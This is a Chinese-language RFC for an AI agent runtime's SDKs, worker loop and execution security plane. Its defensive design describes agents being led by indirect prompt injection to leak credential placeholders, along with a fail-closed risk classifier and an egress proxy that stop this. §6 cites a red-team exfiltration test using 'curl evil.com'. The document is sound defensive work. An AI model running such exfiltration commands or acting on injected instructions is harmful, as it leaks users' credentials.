# RFC-003: DeepStrike v0.3.0 — 薄 SDK、Worker 主循环与执行安全平面设计

> **状态**: Accepted · **目录**: `sdks/typescript`, `sdks/python`, `packages/egress-proxy` · **对应里程碑**: M2 / M3

## 1. 双主力薄 SDK 拓扑（每端 ≤ 4,000 行）

借助 `ds-kernel` + `ds-runtime` 的原生绑定（`napi-rs` / `PyO3`），TS 与 Python SDK 彻底摆脱状态机与存储重复实现，只聚焦 4 个职责：

```text
sdks/{typescript,python}/
├── providers/       # Anthropic / OpenAI Responses & Chat / Gemini / Ollama 流式适配 + ReplayProvider
├── tools/           # @tool 定义、Schema 校验/修复、Streaming、MCP Client（默认零 env 透传）、标准 Always-On 工具
├── runtime/         # RunDriver (~300行)、AlwaysOnWorker (~300行)、DurableFlow (~200行)、AgentStore 异步接口
├── security/        # RiskClassifier 接口、CredentialVault、EgressProxy 配置绑定
└── facade/          # 三层正交对象模型: AgentSpec(defineAgent) + Storage(openLocalStorage/Postgres) + AgentRuntime(createRuntime)
```

> **架构正交原则（Agent 不持有存储设施）**：`AgentSpec`（`defineAgent` / `AgentSpec::new`）是纯粹的无状态声明式蓝图，不持有 `store`、`blobStore` 或任何磁盘路径；存储适配（`SqliteAgentStore`、`LocalFsBlobStore`、`PostgresAgentStore`、`S3BlobStore`、`RemoteRpcAgentStore`）与调度/生命周期由 `AgentRuntime`（`createRuntime` / `AgentRuntime::new`）在宿主侧显式注入并托管（单 Runtime 可共享挂载多个 Agent）。

---

## 2. 核心驱动：300 行 `RunDriver` 与 `AlwaysOnWorker`

### 2.1 `RunDriver`
- 接收 `RunConfig` 或 `(KernelSnapshot, KernelInput)`，通过 `ds_runtime::host_plan` 共享规划循环执行 `step()`；
- 支持显式合作取消（`AbortSignal` / `asyncio.Event` / `CancelToken` → `KernelInput::Cancel`）、单工具超时 `timeoutMs`/`timeout_s`、运行总墙钟超时 `maxRunWallMs`、以及结构化事件流 `RunEvent`（`streamAgent` / `createOtelEventSink`）；
- 对 `write_irreversible` 工具接入 `tool_effect_journal` 两阶段幂等日志（`beginToolEffect` / `finishToolEffect`），重放时遇未知在途态返回 `[EFFECT_OUTCOME_UNKNOWN]` 而非盲目重放副作用；
- 持有租约的 run 在派发 `write_irreversible` 工具前保存检查点（`saveRunCheckpoint`）；Worker 重试同一唤醒时先查检查点，有则以 `driveRun(ctx, { mode: "checkpoint", snapshot })` 从派发点继续，调用保持原 id，日志才能识别（见 RFC-002 §2.11）；
- 并行调度单轮内多个独立 `EffectEnvelope`（`ExecuteTools` + `ResourceOp`）；
- 遇到 `StepOutput.phase == "Suspended"` 时，调用 `store.commitSuspension(...)` 原子落盘并立即退出进程周期（0 Token 等待）；
- 超过内联阈值（默认 8KB）的工具输出先经 `store.putBlob()` 写入 `BlobStore`，只将 `External { blob_ref, sha256, byte_len, preview }` 送入内核。

### 2.2 `AlwaysOnWorker` 与共享 `RuntimeScheduler`
1. **单 Runtime 共享调度器**：`AgentRuntime.start()` 启动单一调度循环，统一执行全局 `pollDueTimers` 与 `pollExpiredSuspensions`、通过 `claimNextReadyWakeup` 跨已挂载 Agent 按并发上限领取唤醒，并在进程内 `inbox.push` / `resolveApproval` 时即时唤醒（零 500ms 轮询延迟）。
2. **租约护栏与 `Pre-Wake`**：领取批次后启动租约心跳（`leaseMs / 3`，续约失败立即以 `LeaseLostError` 中止 Run）→ 执行 **Pre-Wake 0-Token Filter** → 经 `hostPlanWakeup` 生成确定性 `run_id = run:inbox:{event_id}` 与启动/恢复计划 → `driveRun` → `completeRun` 或 `commitSuspension`。
3. **Outbox 投递器**：定期调用 `claimDueOutbox` 领取**本 agent** 的到期消息（领取后置为 `sending`，领取期内其他 worker 拿不到，超时未标记则可被重新领取），按通道发送后原子执行 `markOutboxDelivered`（回写 `comms_history`），失败则 `markOutboxFailed` 退回 `queued` 等待重试；部分配置通过 `hostMergeOutboxPolicy` 保留默认 Start-Quiet 配额。

---

## 3. 代码级 Durable Flow（~200 行，无镜像 DAG）

宿主动态流程直接基于语言原生 `async/await` 与 `ds-runtime` 的 **`RunGroup` + `Step Memoization`**：
- `ctx.agent(stepKey, prompt, opts)` 通过 `hostComputeStepDigest` 计算纳入 `step_key`、`prompt`、`system_prompt`、`tools`、`governance` 与 `model_id` 的规范 SHA-256 摘要；
- 命中 `lookupStepMemo` 直接 0 Token 返回历史结果；遇到审批挂起抛出 `FlowSuspendedError` / `SdkError::Suspended`（不误标 `failed`）；
- 未命中则申请 `RunGroup` 并发与预算槽位，执行 `driveRun` 后原子记录缓存；
- 彻底消除 0.2.x 将 JS/Py 控制流镜像为 Rust DAG 引发的并发与恢复错位 Bug。

---

## 4. 无人值守三层执行安全防线

### 防线 1：工具信任分级与 MCP 零环境透传
- 所有工具显式标注 `trustTier`（`host_trusted | sandboxed | mcp_external`）与 `sideEffect`（`read_only | write_reversible | write_irreversible`）。
- 彻底禁止 `{ ...process.env }` 透传：沙箱工具与外部 MCP 默认在**空环境变量**中启动，仅允许显式白名单键或假占位符。

### 防线 2：Auto-Mode 语义风险分类器（Fail-Closed）
- 规则命中 `auto_or_defer` 时，`ds-kernel` 在 `AuthorizedToolCall` 上标记 `requires_risk_check = true`。
- SDK 侧调用可插拔 `RiskClassifier`（独立轻量模型/规则），传入 `{ triggerTrust, tainted, toolName, argumentsJson, intentSummary }`：
  - 低风险 → 放行执行；
  - 高风险、疑似 Indirect Prompt Injection、或**分类器异常/超时** → **Fail-Closed** 返回 `ToolResultEnvelope::DeferRequested`，驱动 `ds-kernel` 转为 `Suspend(Approval)` 休眠等待人工审批。

### 防线 3：沙箱外 `Credential-Injecting Egress Proxy`（`packages/egress-proxy`）
- 沙箱内工具仅持有不可用的假占位符（如 `ds_ph_github_ro`），所有出站流量强制经过沙箱外宿主 Proxy；
- Proxy 根据 `EgressCredentialBinding { placeholder, vaultKey, allowedHosts, allowedMethods, allowedPathPrefixes, injectIn }` 在网络出口实时替换为真实凭据；
- 一旦被 Prompt Injection 诱导将占位符发送至非白名单域名或未授权 HTTP 方法，Proxy 直接 **403 拦截并触发高优安全审计事件**。

---

## 5. Provider 协议管道与 `ReplayProvider`

1. 4-Slot → 厂商 Prompt Cache 映射（Anthropic `cache_control`、OpenAI 前缀、Gemini CachedContent）。
2. 跨语言共享 Fixture 保护的协议清洗层（修复重复/缺失 `tool_call_id`、标准化 Reasoning Replay Envelope、标准化 `TokenUsage` 回填内核修正压力）。
3. 零成本 `ReplayProvider` + 脱敏录制器，直接支撑 RFC-004 双轨评测。

---

## 6. M2 / M3 验收门禁

1. **杀进程跨期审批冒烟测试（TS & Python 双通）**：Webhook 唤醒 → `AutoOrDefer` 转 `Suspend(Approval)` → `SIGKILL` 杀进程 → 重启并推入审批事件 → 恢复执行 → Outbox 遵守 Quiet Hours/Start Quiet 送达并回写 `comms_history`。
2. **代码量红线**：单端 SDK 核心代码 ≤ 4,000 行，双端共享同一套跨语言回归 Fixtures。
3. **安全红队测试**：MCP/Sandbox 读取 `process.env` 零密钥泄漏；`curl evil.com` 外泄占位符 100% 被 `egress-proxy` 403 拦截；`RiskClassifier` 超时/异常 100% Fail-Closed 转 `Defer`。
